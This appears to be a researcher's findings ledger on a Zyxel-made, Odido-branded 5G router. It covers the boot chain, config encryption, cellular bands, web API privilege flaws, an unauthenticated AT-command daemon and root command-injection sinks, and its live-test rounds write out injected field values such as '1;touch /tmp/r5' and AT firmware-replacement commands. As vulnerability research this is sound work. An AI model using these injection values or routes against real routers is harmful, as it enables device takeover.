# Findings ledger

Format: ID — finding — confidence — evidence. Newest at the bottom. Do not renumber.

## Platform and boot
- **F-001** — Base is OpenWrt 21.02.7 (r16847), MediaTek target `gem6xxx/evb6990_cpe_mt7990_emmc`, Linux 5.4.238 aarch64. — confirmed — `/etc/openwrt_release`, `uname -a` on device.
- **F-002** — 3.8 GB eMMC with 43 GPT partitions plus boot0/boot1; A/B slots for boot, rootfs, lk, tee, md1img, md1dsp and others; slot b active on 4 Dec 2026. — confirmed — `flash_dump_20261204/partition_map.txt`.
- **F-003** — Slots A and B held identical images on 4 Dec 2026 (boot, rootfs, lk SHA-256 match). — confirmed — `flash_dump_20261204/modem_sha256.txt`.
- **F-004** — After every successful boot `zmtk_boot_done` runs `ab_image_sync`, copying the running slot over the other; no old-firmware fallback remains. — confirmed — `/etc/init.d/zmtk_boot_done`, `/lib/upgrade/bootctrl.sh`.
- **F-005** — Rootfs is squashfs under dm-verity (`dm-0`); `/etc` is a tmpfs rebuilt from `/rom/etc` every boot; only `/data` persists. — confirmed — `0mount_all`, `df` on device.
- **F-006** — Zyxel application layer starts from `/etc/rc3.d` via `S99zz_rc3init`; `post.sh` self-tests after 90 s and falls back to a debug login on 192.192.192.4 if zcmd is dead. — confirmed — scripts.

## Configuration system
- **F-010** — All Zyxel settings are owned by `zcmd` + `libzcfg_be.so` (~2,100 functions) on a TR-181 data model; web, REST, TR-069 and CLI are clients on a Unix-socket message bus. — confirmed — decompiled `zcmd.c`, `libzcfg_be.so.c`, `libzcfg_msg.so`.
- **F-011** — Factory defaults in `/etc/sysconfig.tar.gz`; Odido overrides in `/etc/rom_convert` (set/add actions); live config `/xdata/zcfg_config.json`. — confirmed — files.
- **F-012** — Odido branding is data only (no Odido strings in zhttpd or app.js); hiding is done with GUI flags and per-group page lists. — confirmed — round-1 web analysis.
- **F-013** — Stored `_encrypt_` values use a firmware-wide AES key; **backups/ROM-D use a per-device key** — see F-401…F-405. — confirmed.

## Accounts
- **F-020** — Three login groups: high (supervisor, root), medium (admin), low (empty). GUI accounts become Linux users via `chpasswd`; supervisor gets `/bin/sh`, admin gets `zysh`. — confirmed — `be_account_config_init`, runtime `/etc/passwd`.
- **F-021** — Admin password and Wi-Fi key come from the manufacturing record (MRD, `/xnvfile/.xmrd`). — confirmed — `libzyutil` symbols/strings.
- **F-022** — ~~Supervisor password derived from serial~~ superseded by **F-407** (MRD master password first; serial-derived fallback). — confirmed.

## Web interface and API
- **F-030** — All `/cgi-bin/*` handlers are built into `zhttpd` (~85 paths); REST API by `zhttpd_rest` on port 20443. — confirmed — zhttpd data table.
- **F-031** — `/cgi-bin/DAL?oid=` dispatches to 105 handlers in `libzcfg_fe_dal.so`; table dumped to `artifacts/round1_web/daltable.txt`. — confirmed.
- **F-032** — Menus hidden by Odido are hidden only client-side; the API stays reachable. — confirmed — app.js + DAL table.
- **F-033** — DDNS command injection: `beDynamicDnsStart` pastes UpdateURL/HostName unquoted into an ez-ipupdate command written to `/var/spool/cron/ddns/root`, run by crond as root; a newline adds arbitrary cron lines. Works on b17D0430 (we used it). — confirmed — decompiled `libzcfg_be.so.c`, used on device 4 Dec.
- **F-034** — ~~zhttpd HTML-escapes input with an exemption list~~ **wrong: no server-side special-character filtering at all, see F-704.**

## Cellular
- **F-040** — Modem module Quectel RG620T (EU variant) with MediaTek T830, sub-6 only. ~~fw P29~~ **corrected by F-114/F-501: running modem fw is `MOLY.NR16.R2.MD800.MP.V25.2.P47` (2024-07-09).** — confirmed.
- **F-041** — Settings path: data model → `cmctl` → `cm` daemon → `libvdr_mtk_module.so` → MIPC/AT → modem. — confirmed — strings.
- **F-042** — Supported-band list (missing B8/B20/B28/n28) is a hard-coded string in Zyxel's vendor module, not an Odido setting. — confirmed — `libvdr_mtk_module.so` offsets 261080/261120.
- **F-043** — Band locks are sent as `AT+EPBSEH=` bitmasks; a hand-set preferred list with B8/B20/B28/n28 reaches the modem. — likely — strings + tikketak's reports.
- **F-044** — Hidden cell (PCI) lock exists (`cmctl send Pcilock`); 5G SA gated by PLMN whitelist `AT%SAPLMN`. — likely — strings.
- **F-045** — IMS is disabled at boot (`AT+EIMSCFG=0,…`). — confirmed — `disable_ims.sh`.
- **F-046** — No daily reconnect timer in firmware; the ~24 h IP change comes from Odido's network. — likely — no cron/cm timer found.
- **F-047** — `cm` has format strings that log SIM PIN and APN password in plain text to `cm.log`; ~~RAM only~~ **the log is copied to flash hourly (F-201)**; the current log holds no secrets (F-509). — likely

## Updates and remote management
- **F-050** — Nightly FOTA: cron `0 1 * * * periodic_FOTA <random 0–7200>` → `secfota.zyxel.com/5g/` → signed AWS S3 URL → install. Disabled by `PeriodicCheckEnable=0`. — confirmed — decompiled `periodic_FOTA.c`, runtime crontab.
- **F-051** — FOTA also starts on every WAN-up (`beWanConnectionReady`) if the Online-FW-Upgrade Enable flag is set; it was 0 on this unit. — confirmed — `libzcfg_be.so.c` ~line 108770.
- **F-052** — Firmware RSA-4096 signature check runs only if header flag at offset 0x84 == 1; otherwise "not encrypted, continue to normal upgrading". — confirmed — decompiled `zcmdReqFirmwareUpgrade` (`zcmd.c` ~24196–24540).
- **F-053** — TR-069 ACS `acs.indetel.net:7548/rid={IMSI}`; ACS login stored in plain text in `rom_convert`, identical on this unit's live config → shared across units. — confirmed — `rom_convert`, live hash comparison 4 Dec.
- **F-054** — ACS certificate is not checked (`X_ZYXEL_CheckCertificate:false`); FOTA wget and Lifemote curl skip TLS checks. — confirmed — config/strings.
- **F-055** — zyMultiboot listens on the LAN at boot for firmware/config without authentication — confirmed, details F-610/F-611.

## Round 2 (2026-12-04) — details on the pages named in brackets

### Persistent data and device history [02-persistent-data]
- **F-201** — `/xlog` keeps ~5 days of hourly tar.gz snapshots of all `/var/log/*.log` (incl. cm.log), 50 MB cap. — confirmed
- **F-202** — Never-rotated logs: hours-powered counter, `NVLOG/system.log` (every APN connect with band and IP, FOTA failures since Apr 2025), `pwrmonitor.txt` (power every 5 min since Apr 2025). — confirmed
- **F-203** — **dnsmasq logs every DNS query of every LAN client to flash** (~245,000 lines in 5 days), plus DHCP leases, Wi-Fi associations, serving cell. — confirmed
- **F-204** — **Factory reset does not clear `xlog/` or `xnvfile/`**: this second-hand unit still holds the previous user's connection history (Apr 2025–Feb 2026). — confirmed
- **F-205** — Unit history: first use 9 Apr 2025; modem fw P31→P47 on 11 Apr 2025; idle 207 days; used Nov 2025–Feb 2026; idle 149 days; in use from 9 Jul 2026. — confirmed
- **F-206** — b17D0430 probably installed 10 Feb 2026 via a zyMultiboot LAN reflash (refurbishment?). — likely
- **F-207** — Earlier firmware b9D0806; no trace of b7/b11. — confirmed
- **F-208** — Both md1img slots contain modem fw P47 (P29/P31 only in NVRAM history). — confirmed
- **F-209** — Odido's ACS changed the inform interval 86400→3600 s, ParameterKey "AXTRACT PII"; session cookie points to Axiros ACS software. — confirmed/likely
- **F-210** — In the 5 retained days the ACS made 123 hourly sessions, only reading WAN status and Wi-Fi stats incl. associated clients; no settings changed, no downloads. — confirmed
- **F-211** — One kernel crash (vchan_tx_submit) on 12 Jan 2026 with auto-reboot. — confirmed
- **F-212** — MRD record layout mapped; cert/key slots empty; holds a Zyxel Cloud ECDSA cert (Feb 2025); single copy on the eMMC. — confirmed
- **F-213** — No ROM-D; no SMS ever stored; factory Wi-Fi test files left in /xdata. — confirmed
- **F-214** — The rw-partition dump is internally consistent. — confirmed

### Flash layout and boot chain [01-flash-layout]
- **F-101** — GPT with 43 partitions, all "basic data" type GUID; identified by name only. — confirmed
- **F-102** — boot0/boot1: identical MediaTek preloader, built 2025-04-30, project `preloader_evb6990_cpe_mt7990_emmc` (MediaTek reference board name). — confirmed
- **F-103** — tee holds only ARM Trusted Firmware (debug build, "-dirty" tree, `NR5307_TMNL_ACJG_0102`, 2024-11-19); no trusted OS. — confirmed/likely
- **F-104** — lk (Quectel tree) fastboot offers no flash/erase/unlock commands. — confirmed/likely
- **F-105** — seccfg is all zeros → default lock state; never unlocked. — confirmed/guess
- **F-106** — All MTK images and boot carry an RSA-2048-PSS cert chain; one root and one image key sign everything. — confirmed
- **F-107** — Secure-boot enforcement depends on eFuse state, not visible in the dump. — likely
- **F-108** — Chain of trust reaches rootfs: signed boot image holds the dm-verity root hash; recomputed offline and it matches. — confirmed
- **F-109** — rootfs: squashfs 4.0 xz (2024-11-19) + verity hash tree. — confirmed
- **F-110** — misc BCAB block: slot B priority 15 active, both slots marked successful; preloader excluded from ab_image_sync. — confirmed
- **F-111/F-112** — Anti-rollback code exists in preloader/lk (OTP counters) but cert version fields are 0 → older images likely not blocked. — likely/guess
- **F-113** — nvram partition holds modem NVRAM incl. IMEI (private); qraw holds Quectel module records; raw1/raw2 empty. — confirmed
- **F-114** — Modem fw MOLY.NR16.R2.MD800.MP.V25.2.P47 (2024-07-09). — confirmed

### Odido customisation [03-odido-customisation]
- **F-301** — `rom_convert` runs only on the first boot after a firmware upgrade, not after a factory reset. — confirmed
- **F-302** — Shipped defaults are already Odido-tailored (SSID prefix, NL, Dutch, CET, all rom_convert values). — confirmed
- **F-303** — Telnet/SSH services enabled with empty access mode = closed everywhere. — confirmed
- **F-304** — Separate management PDN `fwamanagement01.indetel.net` on Cellular WAN 2 with routes to 62.58.244.20/29 and 10.204.49.172/29. — confirmed
- **F-305/F-306** — GUI Flag1 is rewritten at boot (0x1089522 → 0x1118F423); only six bits are tested by code (VoIP hide, LAN4→WAN, TR-069/064 menus, multi-session, xDSL). — confirmed/likely
- **F-307** — Most `/getWebGuiFlag` flags are compile-time, not Odido config. — confirmed
- **F-308** — `taaaeCustomization` is the main operator lock: non-supervisors see only the SIM tab on Broadband, no guest Wi-Fi, most firewall tabs hidden, purple theme. — confirmed
- **F-309/F-310** — Menu filtered server-side; admin cannot see Firmware Upgrade, TR-069, SNMP, ZyEE, Routing, Time, etc. — confirmed/likely
- **F-311** — Scheduled reboot hidden for all; band lock, IP passthrough, SMS visible to supervisor only. — confirmed
- **F-312** — LifeMote agent off unless the ACS enables it. — confirmed/likely

### Config encryption [04-config-crypto]
- **F-401** — `_encrypt_` values: Base64 AES-256-CBC, EVP_BytesToKey SHA-1, fixed salt, 5 iterations, 19-char firmware-wide constant assembled in zcmdInit1…6 → same on every unit, deterministic. — confirmed
- **F-402** — MRD secrets (`__encrypted__`) use the same scheme with a 27-char constant in libzyenckey → decryptable from any MRD dump. — confirmed (code)
- **F-403** — Backup/ROM-D passphrase is per device: SHA-256(serial ‖ MRD master password ‖ constant), hex, 62 chars. — confirmed
- **F-404** — Backups use `openssl enc -aes256` (OpenSSL 3 defaults: SHA-256, 1 iteration); passphrase briefly visible in the process list. — confirmed/likely
- **F-405** — No integrity protection on any layer; restore only checks the JSON parses. — confirmed
- **F-406** — Decryption of shipped default values validated (20- and 13-char plaintexts, not recorded). — confirmed
- **F-407** — Supervisor/root default = MRD master password, else serial-derived (MD5→hex→MD5→hex→every 3rd char, 8 hex chars); the "new algorithm" only applies to serials from year 2100+. — confirmed
- **F-408** — Decrypting someone else's backup needs their serial and MRD master password. — confirmed
- **F-409** — `checkSerialNumberMatch` gates rom_convert rules by production week, not crypto. — confirmed

### Cellular, measured live [05-cellular-live]
- **F-501** — Quectel RG620T-EU; modem fw P47. — confirmed
- **F-502** — Band-mask decoding (32-bit words, low word first, bit k of word w = band 32w+k+1); current LTE mask = Zyxel's hard-coded list. — confirmed
- **F-503** — **Modem hardware supports B8, B20, B28, B46 and n8, n20, n28** (`AT+EPBSEH=?`); missing only because Zyxel's mask omits them. — confirmed
- **F-504** — RAT 19 (LTE+NR), 5G NSA (EN-DC), no SA registration, CA on. — confirmed
- **F-505** — Live combo B3 20 MHz + B7 20 MHz + B3 10 MHz + n78 + n1. — confirmed/likely
- **F-506** — No modem SIM lock (all 7 categories unlocked). Note: `AT+ESMLCK?` output contains the IMSI. — likely
- **F-507** — `AT%SAPLMN` not supported on this modem fw → Zyxel's SA whitelist code is inert; why no SA is open. — likely
- **F-508** — `AT+EIMSCFG?` returns no values; IMS-off rests on the boot script. — confirmed
- **F-509** — Current cm.log contains no secrets but logs the public IP every few seconds. — confirmed
- **F-510** — Single PDP context IP `fwainternet` on the modem. — confirmed

### Firmware image and update protocols [06-firmware-format]
- **F-601** — Header 0x17c bytes, magic "0RDH", CRC-32 (init 0xFFFFFFFF, no final xor) for header and payload; model check skipped if MRD model ID empty. — confirmed
- **F-602** — Signature (RSA-4096/SHA-512, last 512 bytes) checked only if flag 0x84 == 1. — confirmed (also F-052)
- **F-603** — Image encryption key recoverable with the public key in the rootfs → any NR5307 image can be decrypted. — confirmed
- **F-604** — Payload = gzip tar with `vendor_info` → written to inactive slot per partition (preloader…modem), md5 read-back; slot switch via BCAB in misc. — confirmed
- **F-605** — No anti-rollback in Linux: `zyxelCheckFwVer` is a stub; FOTA treats any different version as new. — confirmed
- **F-606** — Older Odido images would pass Linux checks; bootloader-level rollback unknown. — likely
- **F-607** — FOTA query sends the plain IMEI as auth_code to secfota.zyxel.com without TLS verification. — confirmed
- **F-608** — The FOTA meta "Signature" is an AWS S3 URL signature, not a firmware signature; meta file unsigned. — confirmed
- **F-609** — Auto-install needs auto-upgrade on and FWID in ForceUpgrade; with F-602/F-607/F-608 a WAN man-in-the-middle could push an unsigned image when auto-upgrade is on (off here). — likely
- **F-610/F-611** — zyMultiboot: LAN 10.10.10.254, UDP 5631, multicast 225.0.0.0, 10 s window at boot, "zyx" packets with 16-bit sum; no authentication, unsigned images only, model check bypassable. — confirmed
- **F-612** — `/usr/.cert` keys unused; chkinfo has no caller. — likely

### Web security [07-web-security]
- **F-701** — **Any logged-in account (incl. admin) can read/write any data-model object via `/cgi-bin/<x>?oid=RDM_OID_*`**; only account objects are special-cased. — confirmed (code)
- **F-702** — **Unauthenticated**: `/getCellularBasicInformation` returns IMEI and cell data; `/DevInfo_Get`, `/deviceInfo.page` return serial, MAC, SSIDs. — confirmed (code)
- **F-703** — `/UserLoginCheck` is a second login path without lockout and without RSA/AES wrapping. — confirmed (code)
- **F-704** — No server-side special-character filtering (replaces F-034). — confirmed
- **F-705** — Per-URL privilege check is a stub, only called from dead code. — confirmed
- **F-706** — DAL privilege: high = all, medium = deny-list, missing login level treated as high. — confirmed
- **F-707** — Session cookie ~190 bits (RAND_bytes); sessionkey 15 digits (~47.5 bits) rotated per write request, GET unprotected; fallback to time-seeded rand() if RAND_bytes fails. — confirmed
- **F-708** — Unauthenticated `/getDefaultInformation` runs tar via system() per request; would leak a DefaultPassword if present (not in this build). — confirmed
- **F-709** — Unauthenticated `/tagRestoreDefaultFlag` makes the next firmware upgrade wipe /xdata and /xlog (CSRF-able). — confirmed
- **F-710** — SMS send passes To/Content to system() unescaped (supervisor via DAL). — confirmed (code, untested)
- **F-711** — Diagnostics safe via DAL regex; back end unchecked but runs without a shell (zos_formsys flag 0) → only extra-argument injection, see F-1701/F-1703. — confirmed
- **F-712** — Account names/passwords can inject lines into chpasswd/passwd (newline, colon). — likely
- **F-713** — syslog-ng log server/format fields written unescaped; program-exec plugin shipped. — likely
- **F-714** — zyeecmd built from unescaped fields. — likely
- **F-715** — SNMP community injection not exploitable (no extend/exec); cert import logs the key password. — confirmed/guess
- **F-716** — Username used as a printf format string at login. — confirmed (code), impact unknown
- **F-717** — REST API on 20443: `/api/v1/`, session + sessionkey, TR181/Value limited to 27 objects. — confirmed

### Wi-Fi [08-wifi]
- **F-801** — One MT7990, dual-band only (2.4 GHz ra0–3, 5 GHz rai0–4); no 6 GHz radio. — confirmed
- **F-802** — 4x4 streams configured on both bands. — likely
- **F-803/F-804** — Zyxel's .dat generator can only write Wi-Fi 6 modes (16/17); the GUI accepts be-modes but they are never applied. — confirmed
- **F-805/F-806** — `SupportMLO=false` compiled into zhttpd; MLO forced off (MldGroup=0); `wifi_mlo` oid missing from DAL. — confirmed
- **F-807** — Driver and wpad support Wi-Fi 7/MLO; enabling needs WirelessMode 22/23, MldGroup and `ieee80211be=1`, re-applied after zywifid rewrites. — confirmed/guess
- **F-808** — AFC client is an untouched MediaTek sample (US/test server), never started. — confirmed
- **F-809** — Hidden backhaul SSID 9 is the EasyMesh backhaul (WPA2), disabled but written to the 5 GHz profile. — confirmed
- **F-810** — Client limit 32 per SSID. — confirmed
- **F-811** — Placeholder RADIUS server/key in code (802.1X off), TWT off. — confirmed

## Round 3 — verification on the device (2026-12-04) [07-web-security, 10-verification]
- **F-901** — Verified: without login, `/getCellularBasicInformation` returns the IMEI, cell ID, TAC, PCI, bands and signal (cell ID + TAC = approximate location); `/getBasicInformation` returns model and firmware; `/getDefaultInformation` returns the default LAN IP and the generic Zyxel default password "1234" (not this unit's admin password); `/getCustomizationData` and `/getWebGuiFlag` return feature flags. DAL itself correctly returns 401. — confirmed (live)
- **F-902** — **Unauthenticated denial of service**: a GET of `/DevInfo_Get` or `/deviceInfo.page` crashes zhttpd (SIGSEGV; root cause F-1709/F-1710 — note: the two URLs map to the libclinkc and json-c signatures the other way round than first written), core dump in `/tmp/coredump`; a watchdog restarts it after ~2–4 s. Corrects F-702 for these two paths (they crash instead of leaking). — confirmed (live, 3 cores in `artifacts/r3_verify/cores`)
- **F-903** — **Unauthenticated AT-command access**: `atcid` listens on TCP 0.0.0.0:17171; from the LAN it accepts raw AT commands without any authentication (tested only `AT` and `ATI`). Any LAN or main-Wi-Fi client can control the modem (bands, attach/detach, APN, SMS…). Guest Wi-Fi is blocked by INPUT_GUESTAP; WAN blocked by the final DROP rule. — confirmed (live)
- **F-904** — WAN exposure: INPUT ends with `! -i br+ -j DROP`; web (80/443) and SSH only accepted on br+; from the WAN only port 443 from Odido management nets 10.1.3.0/24 and 10.204.49.172 (SP trust domain); TR-069 chain empty while CWMP is off. All bugs above are LAN-side only. — confirmed (live iptables)
- **F-905** — Listening services: dropbear 22, dnsmasq 53/67, zhttpd 80/443, zhttpd_rest 20443 (+udp 263), zupnp 38400/1900 (LAN IP), dhcp6s 547, atcid 17171, zywifid udp 60006. — confirmed (live netstat)
- **F-906** — Verified F-709: unauthenticated `GET /tagRestoreDefaultFlag` returns `Recv_TagRestoreDefaultFlag: true` and creates `/tmp/tagRestoreDefaultFlag` (RAM); zcmd's upgrade path then wipes `/xdata` and `/xlog`. Flag removed after the test. — confirmed (live)
- **F-907** — Verified F-701 (read): logged in as `admin` (level medium), `GET /cgi-bin/<any>?oid=RDM_OID_MGMT_SRV` returns the TR-069 object including Odido's ACS password (15 chars) and connection-request password (12 chars) **in plain text**. Also readable: login-group page lists. — confirmed (live)
- **F-908** — Verified F-701 (write): as `admin`, `PUT /cgi-bin/<any>?oid=RDM_OID_MGMT_SRV&iid=[0,0,0,0,0,0]&sessionkey=…` with `{"PeriodicInformInterval":3601}` changed the supervisor-only TR-069 setting (confirmed with ztr69cli); restored to 3600 via SSH. Without the `iid` parameter the write is refused (`ZCFG_INVALID_ARGUMENTS`). — confirmed (live)
- **F-909** — Authenticated crash: the same PUT crashed zhttpd (SIGSEGV in libc called from json-c), after the value was written; all sessions are lost when zhttpd restarts. — confirmed (live, core in `artifacts/r3_verify/cores`)
- **F-910** — Injection test via raw object write (F-711): as `admin`, NSLookupDiagnostics.HostName `example.com;touch /tmp/inj_ok` + DiagnosticsState Requested → back end logged `Command nslookup -h example.com;touch /tmp/inj_ok -c 1 -w 2000 >/var/diagResult` but the marker file was **not** created. `zos_formsys` (libzos) does not run commands through a shell for `;`; this diagnostic is **not** injectable this way. The raw write itself is accepted (F-908), and TR-069's own validator rejects an empty HostName that the web path accepts. — confirmed (live)
- **F-911** — A further zhttpd crash on that write (SIGSEGV in libc); every authenticated catch-all PUT so far crashed zhttpd after applying. — confirmed (live)

## Round 4 — band test (2026-12-04) [05-cellular-live]
- **F-1001** — `mtkSetBandLock` (libvdr_mtk_module 0x11c788): with PreferredBands "Auto" it uses Zyxel's hard-coded supported list; with an explicit list it only regex-checks `B<n>`/`n<n>` and sends the bands as-is via AT+EPBSEH, without checking them against the supported list. — confirmed (code)
- **F-1002** — Setting `X_ZYXEL_PreferredBands` to Zyxel's list + B8,B20,B28,n8,n20,n28 (without B5/n5) via ztr69cli changed the modem mask accordingly (verified with AT+EPBSEH?); internet stayed up. — confirmed (live)
- **F-1003** — At this location (250 m from a 10 Gbps n78 site) the network did not schedule any low band; the anchor moved B3→B7 and the combo stayed 3 LTE CC + n78 + n1. Speed over laptop Wi-Fi: 362/99 → 393/105 Mbps (3 runs each, within normal variation). Low bands give no measurable gain here; expected benefit is for weak-signal/indoor/rural locations. — confirmed (live)
- **F-1004** — Reverted to Auto: modem mask back to Zyxel's list (verified); anchor stayed B7 until the next re-attach. — confirmed (live)

## Round 5 — static analysis of remaining vendor code (2026-12-04) [12–17]

### AT daemon, TCP 17171 [12-at-daemon]
- **F-1201** — atcid binds 0.0.0.0:17171 by hard-coded address, every boot mode, no auth/allow-list. — confirmed (code)
- **F-1202** — One client at a time; modem commands forwarded unfiltered via MIPC. — confirmed
- **F-1203** — 82 AP-side commands (11 atcid, 46 Quectel in libql_atcmd inside atcid as root, 25 via atci_service); only filter is a 7-char blacklist on the Quectel table. — confirmed
- **F-1204** — **`AT+QFOTADL="<url>"` downloads any URL to /tmp/sysupgrade.bin and `AT+QFOTAUPG` runs sysupgrade as root — unauthenticated firmware replacement from the LAN** (combined with F-602/F-604). — likely (code)
- **F-1205** — Unauthenticated A/B slot rollback, reboot/power-off, serial/MAC writes, ADB toggle, GPIO, clock, radio off, network reset. — confirmed (code)
- **F-1206** — Stack overflow in `quectel_at_qxqcn_hdlr` (127 bytes into 64; no canary, non-PIE) — unauthenticated memory corruption in a root process. — confirmed overflow / likely control / guess RCE
- **F-1207/F-1208** — Unbounded copies into global buffers; modem replies into 2 KB buffer. — likely/guess
- **F-1209** — TCP line reader bounded (0x1800). — confirmed
- **F-1210** — `AT+EGMR` (IMEI/NV write) passed to modem; acceptance unknown. — guess
- **F-1211** — Browser POST to 17171 may execute body lines starting with AT (cross-protocol). — guess
- **F-1212** — `AT+QITC` config missing; sys commands inert. — likely

### UPnP [13-upnp]
- **F-1301** — **Unauthenticated LAN command injection (probably root): NewInternalClient/NewRemoteHost (15 chars) unquoted into iptables via system() in AddPortMapping/DeletePortMapping.** — confirmed (code), not executed
- **F-1302/F-1303** — Any LAN client can map WAN ports to any LAN host and list/overwrite/delete all mappings; no auth. — confirmed
- **F-1304** — Lease 0 accepted, no cleanup, no count limit. — confirmed/likely
- **F-1305** — Unauthenticated generic Set* actions (connection type, enable, timers). — likely/guess
- **F-1306** — SUBSCRIBE accepts any CALLBACK (CallStranger class). — confirmed
- **F-1307** — Mapping to the router itself / WAN relay blocked by firewall. — likely
- **F-1308/F-1309** — libclinkc memory-exhaustion DoS; zupnp NULL crashes. — likely
- **F-1310** — libclinkc crash site = cg_list_next / cg_http_headerlist_get (see F-1709). — likely
- **F-1311** — No Host-header check → DNS rebinding could make F-1301 web-reachable. — guess
- **F-1312** — Unauthenticated device description reveals serial/UDN. — confirmed (code)

### EasyMesh [14-easymesh]
- **F-1401/F-1402** — With EasyMesh off only `wapp` runs; mesh stack has no TCP/UDP port by default (raw 1905 on br0 when enabled). — confirmed (code)
- **F-1403** — When enabled: no 1905 authentication; any LAN host can obtain Wi-Fi/backhaul credentials via WPS M1/M2. — likely
- **F-1404** — Heap overflow in 1905 fragment reassembly. — likely
- **F-1405** — Crash in beacon-metrics TLV parser (length 0). — likely
- **F-1406** — Zyxel vendor reboot/factory-reset 1905 commands only check AL MAC; refused in controller role. — confirmed
- **F-1407** — wapp passes WPS-received SSID/PSK unquoted into system() (agent/extender role). — confirmed code / guess reachability
- **F-1408/F-1409** — Wireless-settings path escapes correctly; canaries/fortify present. — confirmed
- **F-1410** — `/etc/map/wts_bss_info_config` holds the Wi-Fi password in plain text; wapp can write PMK to /tmp/pmk.txt. — confirmed
- **F-1411** — zy1905App MAC argument unvalidated (low risk). — guess

### TR-069, GNSS, AFC [15-tr069-gnss]
- **F-1501** — TLS fully off for TR-069 sessions and downloads; http:// accepted. — confirmed
- **F-1502** — **"X ZYXEL Script" downloads run as root via system(); `DownloadScriptTR69` is true in this unit's config** → anyone impersonating the ACS gets root. — confirmed (code+config)
- **F-1503** — ACS can replace ROM-D (survives factory reset); TR-069 firmware has the same weak signature check. — confirmed
- **F-1504** — ChangeDUState → zyeecmd via popen with ACS values; opkg installs unsigned packages (needs an EE). — likely
- **F-1505** — Lifemote URL unquoted into a script fetched with curl -k and run as root. — confirmed
- **F-1506** — ACS could reach the DDNS cron injection. — likely
- **F-1507** — ACS Upload of config sends all passwords to an ACS-chosen URL. — confirmed
- **F-1508** — Connection-request ports only on the management interface; Digest auth; password printed to stdout. — confirmed/likely
- **F-1509** — ztr69 still starts with CWMP=0 but idles; no queued jobs on 4 Dec. — likely
- **F-1510** — mnld downloads EPO from MediaTek with TLS verified, no device ID; runs as root. — confirmed
- **F-1511** — No GNSS position exposed. — likely

### zysh, test tools, physical [16-zysh-test-tools]
- **F-1601** — admin is a non-root uid with zysh. — confirmed
- **F-1602/F-1603** — zysh: traceroute/tcpdump via system(); filter misses newline → likely shell as admin uid. — confirmed/likely
- **F-1604** — zcfg sockets are 0777 with no caller check → any local user can drive root zcmd (admin → root with F-1603). — confirmed perms / likely trust
- **F-1605** — dropbear allows port forwarding to localhost services. — likely
- **F-1606** — meta_tst runs as root every boot, waiting for "calibration" on atcid's socket to enter factory mode (NVRAM/IMEI write). — confirmed (trigger reachability open)
- **F-1607** — adbd_usb runs as root without auth (USB device mode only, MRD bit). — confirmed
- **F-1608** — Nothing starts mtk_dut/wfa_*/ated/mfgbtn; if started they are unauthenticated system() front-ends. — confirmed
- **F-1609** — AT+QADBCTL only restarts USB. — confirmed
- **F-1610** — Serial console: root shell without password unless ttylogin=1; with login, firmware-wide root hash. — confirmed
- **F-1611** — post.sh fallback starts no login service. — likely
- **F-1612** — Buttons: reset ≥5 s factory reset; reset at power-on config wipe; WPS 3–10 s, ≥10 s Wi-Fi toggle. — confirmed
- **F-1613** — MRD bit 1 opens modem logging on 0.0.0.0:10001. — confirmed

### Command sinks and crashes [17-sinks-and-crashes]
- **F-1701** — `zos_formsys(1,…)` = system() (54 sites); `zos_formsys(0,…)` = argv split, no shell (`;` truncates, ` >` redirects, `&` background, spaces add args). — confirmed
- **F-1702** — 82 sites pass a built command as format string (zcmd crash, maybe more). — confirmed code / impact guess
- **F-1703** — ping/traceroute/nslookup back ends use no-shell mode → only argument injection. — confirmed
- **F-1704** — **admin→root candidate: IPv6Address.IPAddress unescaped into `ip -6 addr add` via system(); validator is a stub.** — likely
- **F-1705** — **admin→root candidate: static route DestSubnetMask/GatewayIPAddress into `route add` via system(); replayed at boot.** — likely
- **F-1706/F-1707/F-1708** — PPP local IP, DS-Lite endpoint, ZyEE CmdLine sinks. — guess/likely
- **F-1709/F-1710** — Both unauthenticated zhttpd crashes = handler writes JSON into the wrong pointer and corrupts it (−4 GiB); DoS only. — likely
- **F-1711** — Authenticated PUT crash = double free in the generic handler (heap corruption); beyond DoS unknown. — confirmed defect / likely link
- **F-1712** — Object number = byte offset in zcfg_schema.bin (maps code to parameter names). — confirmed

## Round 6 — verification of round-5 findings (2026-12-04) [10-verification]
- **F-1801** — Verified running as root: zupnp (`-N`), atcid (libql_atcmd loaded), atci_service, zcmd, zhttpd, adbd_usb, mnld, lppe_service, ztr69 (idle). zcfg socket dir and sockets are 0777. `DownloadScriptTR69=true`, `CheckCertificate=false`, `ttylogin=1`. `/etc/map/wts_bss_info_config` (Wi-Fi password) is world-readable (0644). — confirmed (live)
- **F-1802** — **Secure boot is disabled in eFuse**: `AT+QSECBOOT="status"` → 0 (handler reads mtk-devinfo0 offset 0x140, read-only). Answers Q-012: the boot chain does not enforce signatures in hardware, which makes F-1204/F-602 firmware replacement likely persistent. — confirmed (live) / persistence likely
- **F-1803** — AT test forms over TCP 17171 without login: `AT+QXQCN=?` answers (the F-1206 overflow handler is reachable), `AT+QFOTADL=?`/`AT+QFOTAUPG=?` → "Not Implement" (handlers present, as predicted), `AT+QBOOTCTRL=?` → ("reset","switch"), `AT+QADBCTL?` → 0. — confirmed (live)
- **F-1804** — UPnP: read actions answer without login; **AddPortMapping is silently dropped on this unit** because the handler requires the WAN object type 0x162d0 (IP-routed WAN) and the cellular WAN fails that check; no mapping can be created, so F-1301/F-1302 are not reachable on Klik&Klaar's cellular-only configuration (likely reachable on Ethernet-WAN units). — confirmed (live + code)
- **F-1805** — **Command injection as root via static route `DestSubnetMask` confirmed**: value `1;touch /tmp/r5` on a new IPv4Forwarding entry created `/tmp/r5` owned by root. Tested via ztr69cli (same back end as the web catch-all, which admin can write per F-908). Restored. — confirmed (live)
- **F-1806** — **Command injection as root via LAN `IPv6Address.IPAddress` confirmed**, even with IPv6 disabled on the LAN: value `fd00::1;touch /tmp/r6` created `/tmp/r6` owned by root. Restored. — confirmed (live)

## Round 7 — AT firmware-route verification (2026-12-04) [10-verification, 12-at-daemon]
- **F-1901** — Verified without login: `AT+QFOTADL="http://<lan>/file"` downloaded an arbitrary file to `/tmp/sysupgrade.bin` (root-owned, 0777) and answered OK. — confirmed (live)
- **F-1902** — Verified without login: `AT+QFOTAUPG` answered OK and atcid (root) launched `/sbin/sysupgrade -v /tmp/sysupgrade.bin` (syslog `atcid[794]: upgrade: upgrade image decompress check`). The test file was a text file, so sysupgrade stopped at its first check and deleted it; nothing was flashed (misc BCAB block unchanged, no reboot). — confirmed (live)
